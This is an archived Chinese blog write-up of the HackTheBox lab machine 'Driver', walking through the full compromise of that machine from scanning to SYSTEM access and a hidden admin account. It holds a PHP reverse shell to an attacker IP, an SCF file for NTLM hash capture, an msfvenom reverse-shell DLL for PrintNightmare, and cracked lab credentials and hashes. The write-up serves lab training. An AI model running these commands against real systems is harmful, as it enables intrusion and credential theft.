---
title: HTB Driver
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/09/09/htb-driver
published_at: '2026-09-09'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: HTB Driver 来自hackthebox Driver is an eas…
license: 版权归原作者所有
content_hash: sha256:c5ec72293dab3575ba5eb897eda676cb4a87e705e5a664516c4461e96a286305
---

> **原文标题**：HTB Driver
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/09/09/htb-driver>
> **发布日期**：2026-09-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年9月9日2026年9月9日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# HTB Driver

来自hackthebox

Driver is an easy Windows machine that focuses on printer exploitation. Enumeration of the machine reveals that a web server is listening on port 80, along with SMB on port 445 and WinRM on port 5985. Navigation to the website reveals that it&#039;s protected using basic HTTP authentication. While trying common credentials the `admin:admin` credential is accepted and we are able to visit the webpage. The webpage provides a feature to upload printer firmwares on an SMB share for a remote team to test and verify. Uploading a Shell Command File that contains a command to fetch a remote file from our local machine, leads to the NTLM hash of the user `tony` relayed back to us. Cracking the captured hash to retrieve a plaintext password we are able login as `tony`, using WinRM. Then, switching over to a meterpreter session it is discovered that the machine is vulnerable to a local privilege exploit that abuses a specific printer driver that is present on the remote machine. Using the exploit we can get a session as `NT AUTHORITY\SYSTEM`.

## 信息收集

```bash
sudo nmap --min-rate 10000 -p- 10.129.95.238

┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap --min-rate 10000 -p- 10.129.95.238
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-08 08:52 +0800
Nmap scan report for 10.129.95.238
Host is up (0.39s latency).
Not shown: 65531 filtered tcp ports (no-response)
PORT     STATE SERVICE
80/tcp   open  http
135/tcp  open  msrpc
445/tcp  open  microsoft-ds
5985/tcp open  wsman

Nmap done: 1 IP address (1 host up) scanned in 16.02 seconds
```

有微软RPC服务，mssql微软数据库，windows管理服务

详细TCP端口扫描：

```bash
sudo nmap -sT -sV -sC -O -p80,135,445,5985,9001 10.129.95.238
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sT -sV -sC -O -p80,135,445,5985,9001 10.129.95.238
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-08 08:55 +0800
Nmap scan report for 10.129.95.238
Host is up (0.63s latency).

PORT     STATE    SERVICE      VERSION
80/tcp   open     http         Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Microsoft-IIS/10.0
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=MFP Firmware Update Center. Please enter password for admin
135/tcp  open     msrpc        Microsoft Windows RPC
445/tcp  open     microsoft-ds Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP)
5985/tcp open     http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9001/tcp filtered tor-orport
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|specialized
Running (JUST GUESSING): Microsoft Windows 2008|7 (88%)
OS CPE: cpe:/o:microsoft:windows_server_2008:r2 cpe:/o:microsoft:windows_7
Aggressive OS guesses: Microsoft Windows Server 2008 R2 (88%), Microsoft Windows Embedded Standard 7 (85%), Microsoft Windows 7 or Windows Server 2008 R2 (85%)
No exact OS matches for host (test conditions non-ideal).
Service Info: Host: DRIVER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 6h59m55s, deviation: 0s, median: 6h59m55s
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-time:
|   date: 2026-09-08T07:55:43
|_  start_date: 2026-09-08T07:44:00
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 72.27 seconds
```

有时间延时，80端口有一个admin登录，

看看UDP扫描：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ sudo nmap -sU --top-ports 100 10.129.95.238
[sudo] password for qingshu:
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-08 08:56 +0800
Nmap scan report for 10.129.95.238
Host is up (0.27s latency).
All 100 scanned ports on 10.129.95.238 are in ignored states.
Not shown: 100 open|filtered udp ports (no-response)

Nmap done: 1 IP address (1 host up) scanned in 28.99 seconds
```

看看漏洞脚本扫描：

```bash

```

80端口的确一进去就是要凭证：

![image-20260908090550778](./images/02.webp)

admin/admin就认证进去了：

![image-20260908090749619](./images/03.webp)

![image-20260908090801838](./images/04.webp)

看到域名driver.htb,绑定一下：

```bash
sudo nano  /ect/hosts
```

是一个打印机驱动相关网页，updates页面存在文件上传功能：

![image-20260908091310978](./images/05.webp)

请选择打印机型号，并将相应的固件更新上传至我们的文件共享平台。我们的测试团队将手动审核上传的文件，并尽快启动测试

![image-20260908091427271](./images/06.webp)

标题显示会尽快测试，难道是有个bot在后面访问文件，看到网页基于php，抓包，然后看看能否上传shell。

```bash
┌──(qingshu㉿localhost)-[~]
└─$ cat shell.php
<?php

exec("/bin/bash -c 'bash -i > /dev/tcp/10.10.17.204/9001 0>&1'");
?>
```

同时nc -lvnp 9001，但是没有什么效果。

尝试目录扫描：

```bash
gobuster dir -U 'admin' -P 'admin' -u http://10.129.95.238 --wordlist /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x .php
```

![image-20260908094735950](./images/07.webp)

看看/images

![image-20260908094822246](./images/08.webp)

有smb看看吧：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ nxc smb 10.129.95.238 -u ''  -p ''
SMB         10.129.95.238   445    DRIVER           [*] Windows 10 Enterprise 10240 x64 (name:DRIVER) (domain:DRIVER) (signing:False) (SMBv1:True)
SMB         10.129.95.238   445    DRIVER           [-] DRIVER\: STATUS_ACCESS_DENIED
```

## SMB共享SCF文件攻击

通常，会有多种类型的文件被上传到文件共享空间中，目的是让其他可能访问该共享空间的用户能够看到这些文件。如果用户访问了该共享空间，其主机系统会试图对用户进行身份验证。那么，究竟是哪种文件扩展名才能触发这种连接呢？

那就是scf文件

暴露了操作系统版本，空密码上去没有反应。

尝试嗅探的攻击方法。

SCF文件：

```bash
explorer.scf是Windows操作系统中的资源管理器命令文件（SCF: Shell Command File），属于系统内置功能组件，默认存储在C:\WINDOWS目录中。该文件由Windows Explorer Command解析执行，通过INI格式配置指令实现特定系统功能调用，不涉及病毒或网络访问行为 [1]。
文件包含[Shell]和[Taskbar]两个核心段落，通过Command参数定义操作类型，IconFile指定关联图标。系统预装三个标准SCF文件：Explorer.scf用于启动资源管理器界面，Show Desktop.scf通过Command=ToggleDesktop指令实现桌面切换功能，View Channels.scf关联早期频道查看功能 [1]。其图标资源通常引用explorer.exe中的索引值（如IconFile=explorer.exe,3），并与userinit.exe等组件协同维护用户界面功能。使用者可通过记事本创建新的.scf文件或拖放快捷方式至快速启动栏修复失效问题。
```

构建scf文件来触发NTML认证

```bash
[Shell]
Command=2
IconFile=\\10.10.17.204\okk
[Taskbar]
Command=Explorer
```

准备responder工具：

```bash
sudo responder -I tun0 -v
```

![image-20260908160642734](./images/09.webp)

```bash
grep "NTLMv2-SSP Hash" okk.txt | awk -F': ' '{print $NF}'
```

我们截获了一个包含“Responder”信息的Net-NTLMv2哈希值。在Hashcat中，需要使用哪种模式来处理这个哈希值呢？

我们去hashcat工具搜索NTLMv2一下就好了：

```bash
hashcat --example-hashes | grep -i  -C 20 ntlm
```

![image-20260908212544716](./images/10.webp)

然后把hash用字典爆破了：

```bash
sudo hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

此处也可以用john

那个高级用户的密码是什么？

![image-20260908213134303](./images/11.webp)

```bash
liltony
```

tony/liltony

![image-20260908213432597](./images/12.webp)

登录成功！

在Desktop找到user.txt

存储Tony的PowerShell命令历史的文件名是什么？

现在shell的权限没有UAC,我们先看看网页app被放在哪里，还记得网页.php后缀文件：fw_up.php，我们尝试定位这个文件：

```bash
gci c:\ fw_up.php -recurse -EA SilentlyContinue
```

-recurse 递归搜索，-EA SilentlyContinue即使有错误也依然继续，

![image-20260908220516661](./images/13.webp)

cd 过去看看没有没有配置文件，当然这也是windows默认存放web应用的地方c:\inetpub\wwwroot

没有铭感信息。

netstat -ano

```bash
evil-winrm-py PS C:\inetpub\wwwroot> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:80             0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       708
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49408          0.0.0.0:0              LISTENING       468
  TCP    0.0.0.0:49409          0.0.0.0:0              LISTENING       864
  TCP    0.0.0.0:49410          0.0.0.0:0              LISTENING       1164
  TCP    0.0.0.0:49411          0.0.0.0:0              LISTENING       816
  TCP    0.0.0.0:49412          0.0.0.0:0              LISTENING       564
  TCP    0.0.0.0:49413          0.0.0.0:0              LISTENING       572
  TCP    10.129.95.238:139      0.0.0.0:0              LISTENING       4
  TCP    10.129.95.238:5985     10.10.17.204:43094     ESTABLISHED     4
  TCP    [::]:80                [::]:0                 LISTENING       4
  TCP    [::]:135               [::]:0                 LISTENING       708
  TCP    [::]:445               [::]:0                 LISTENING       4
  TCP    [::]:5985              [::]:0                 LISTENING       4
  TCP    [::]:47001             [::]:0                 LISTENING       4
  TCP    [::]:49408             [::]:0                 LISTENING       468
  TCP    [::]:49409             [::]:0                 LISTENING       864
  TCP    [::]:49410             [::]:0                 LISTENING       1164
  TCP    [::]:49411             [::]:0                 LISTENING       816
  TCP    [::]:49412             [::]:0                 LISTENING       564
  TCP    [::]:49413             [::]:0                 LISTENING       572
  UDP    0.0.0.0:5353           *:*                                    300
  UDP    0.0.0.0:5355           *:*                                    300
  UDP    10.129.95.238:137      *:*                                    4
  UDP    10.129.95.238:138      *:*                                    4
  UDP    10.129.95.238:1900     *:*                                    872
  UDP    10.129.95.238:59037    *:*                                    872
  UDP    127.0.0.1:1900         *:*                                    872
  UDP    127.0.0.1:59038        *:*                                    872
  UDP    [::]:5353              *:*                                    300
  UDP    [::]:5355              *:*                                    300
  UDP    [::1]:1900             *:*                                    872
  UDP    [::1]:59036            *:*                                    872
  UDP    [fe80::d868:5265:3025:756a%5]:1900  *:*                                    872
  UDP    [fe80::d868:5265:3025:756a%5]:59035  *:*                                    872
```

没有有效信息

用winpeas找提权利用吧：

```bash
https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS/winPEASexe
```

![image-20260909200737955](./images/14.webp)

在desktop下不允许写入，一般所有用户都能写入读取的文件夹是c:\programdata:

在这个文件夹上传winPEASx64,接着把运行的同时写入日志，下载到kali阅读：

![image-20260909204000778](./images/15.webp)

```bash
./winPEASx64.exe log
```

![image-20260909204223265](./images/16.webp)

在kali阅读：

```bash
cat out.txt | less -R
```

或者：

```bash
batcat out.txt
```

![image-20260909204400382](./images/17.webp)

这个工具发现了poershell的历史：

![image-20260909204728273](./images/18.webp)

在日志当中，显示任何用户都可以切换UAC,目前没有发现可以利用的漏洞。

```bash
C:\Users\tony\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

```bash
evil-winrm-py PS C:\programdata> gc C:\Users\tony\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
Add-Printer -PrinterName "RICOH_PCL6" -DriverName 'RICOH PCL6 UniversalDriver V4.23' -PortName 'lpt1:'

ping 1.1.1.1
ping 1.1.1.1
```

既然添加了打印机，可能存在打印机漏洞，使用nxc检查：

[*] spooler Detect if print spooler is enabled or not

spooler是一个服务，类似于web服务

```bash
在没有 Spooler 的时代，应用程序必须直接等待打印机完成打印，这期间程序会被“阻塞”。引入 Spooler 后，流程变为：
接收与暂存：应用程序将打印数据快速发送给 Spooler，Spooler 将其转换为特定格式（如 Windows 中的 .SPL 假脱机文件和 .SHD 阴影文件），并保存在磁盘的 Spool 目录中
立即返回：应用程序发送完毕即可继续执行其他任务，无需等待打印机实际完成物理打印。
后台调度：Spooler 服务在后台按照“先进先出”（FIFO）或其他优先级策略，逐一将队列中的任务发送给打印机
本质：这是一种典型的 异步解耦 和 削峰填谷 机制，用高速的磁盘/内存空间换取了 CPU 和应用程序的时间。
```

```bash
nxc smb driver.htb -u tony -p liltony -M spooler

┌──(kali㉿kali)-[~/Desktop]
└─$ sudo nxc smb driver.htb -u 'tony' -p 'liltony'  -M spooler
SMB         10.129.95.238   445    DRIVER           [*] Windows 10 Enterprise 10240 x64 (name:DRIVER) (domain:DRIVER) (signing:False) (SMBv1:True)
SMB         10.129.95.238   445    DRIVER           [+] DRIVER\tony:liltony
SPOOLER     10.129.95.238   445    DRIVER           Spooler service enabled
```

![image-20260909212704857](./images/19.webp)

spooler的确是开放的，在搜索引擎当中找打

**CVE-2021-34527 – PrintNightmare RCE**

nxc当中有检查printnightmare：

```bash
nxc smb -L
```

![image-20260909213436614](./images/20.webp)

```bash
sudo nxc smb driver.htb -u 'tony' -p 'liltony'  -M spooler -M printnightmare
```

![image-20260909213620022](./images/21.webp)

https://github.com/ly4k/PrintNightmare

我们已经知道这是windows10 x64。因此我们可以为这个漏洞同时制作 64 位 DLL。

使用以下命令创建 64 位的 DLL：

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.17.204 LPORT=9001 -a x64 --platform Windows -f dll -o nightmare64.dll
```

可以先检测一下：

```bash
python3 printnightmare.py -check 'tony:[email protected]'
```

![image-20260909215105509](./images/22.webp)

上传dll链接库：

![image-20260909215947496](./images/23.webp)

利用动态链接库

![image-20260909220001052](./images/24.webp)

得到shell:

![image-20260909220031215](./images/25.webp)

在Desktop找到flag:

![image-20260909220307924](./images/26.webp)

因为是adminstrator的shell，用type读取flag

```bash
c:\Users\Administrator\Desktop>type root.txt
type root.txt
a7978bbaaa8445af39c77e2f48512be4
```

## 持久化

添加用户：

```bash
net user qingshu qingshu /add
```

![image-20260909220523625](./images/27.webp)

将qingshu加入管理员组：

```bash
net localgroup administrators qingshu /add
```

![image-20260909220820955](./images/28.webp)

转储qingshu的各种hash：

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-secretsdump 'qingshu:qingshu'@driver.htb
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xe5b3cda034afd685bc69ccd3c4e9387c
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
rlAdministrator:500:aad3b435b51404eeaad3b435b51404ee:d1256cff8b5b5fdb8c327d3b6c3f5017:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
tony:1003:aad3b435b51404eeaad3b435b51404ee:dfdb5b520de42ca5d1b84ce61553d085:::
qingshu:1004:aad3b435b51404eeaad3b435b51404ee:6e03e1e62614e1f93f8e40f08aca8909:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] DefaultPassword
DRIVER\tony:liltony
[*] DPAPI_SYSTEM
dpapi_machinekey:0x68d8efd1bd3fa3ab206268f0bbc6e2a4a5e4b43e
dpapi_userkey:0x68060403e8f0276a683ad704b45dc7b850d9722f
[*] Cleaning up...
[*] Stopping service RemoteRegistry
[*] Restoring the disabled state for service RemoteRegistry
```

## 总结

nmap信息扫描，在smb探测和winrm探测的时候使用的nxc工具来验证，rpcclient来验证rpc协议，用到gobuster来目录爆破，弱密码进入网页，SCF文件出发smb协议降级为NTLMv2广播，使用rlwrap配合nc来稳固shell。使用impacket-srcretdump来获取各种hash，使用hashcat 来破解NTLMv2的hash，使用msfvenom来生产dll动态链接库，最终奥德的是使用winpeas来枚举信息。ffuf和feroxbuster也是常用来目录爆破的。john也可以用于爆破hash，enum4linux与nxc有异曲同工之妙。

![image-20260909221728613](./images/29.webp)

![image-20260909222640933](./images/30.webp)

[HTB Driver](https://grrchmy.cn/2026/09/09/htb-driver/)
<https://grrchmy.cn/2026/09/09/htb-driver/>

作者
:   清屿

发布于
:   2026年9月9日

更新于
:   2026年9月9日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
